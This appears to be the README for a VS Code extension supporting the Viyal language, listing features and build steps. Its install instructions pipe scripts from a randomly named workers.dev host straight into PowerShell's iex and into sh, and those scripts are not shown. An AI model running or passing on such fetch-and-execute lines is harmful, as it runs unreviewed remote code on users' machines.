# Viyal for VS Code

Official Visual Studio Code extension for the **Viyal** programming language (`.vyl`, `.viyal`).

## Features
- Syntax highlighting (TextMate grammar with string interpolation `${...}`, stdlib modules, closures, and null-safety operators)
- Live diagnostics (`publishDiagnostics`)
- Hover type & signature info (`textDocument/hover`)
- Go-to-definition (`textDocument/definition`)
- Keyword, symbol, stdlib, and `.`-triggered dot-member autocompletion (`textDocument/completion`)
- Format Document / Format on Save (`textDocument/formatting`)

## Requirements
Install the Viyal CLI (v0.3.3+) so `viyal` is on your `PATH`, or configure `viyal.serverPath` in VS Code Settings:

```powershell
# Windows (PowerShell)
irm https://solitary-flower-2058.ap-raja1234.workers.dev/install.ps1 | iex
```

```bash
# Linux / macOS
curl -fsSL https://solitary-flower-2058.ap-raja1234.workers.dev/install.sh | sh
```

## Build Locally
```bash
cd editors/vscode
npm install
npm run compile
```
Open `editors/vscode` in VS Code and press `F5` to launch an Extension Development Host with Viyal language support active.
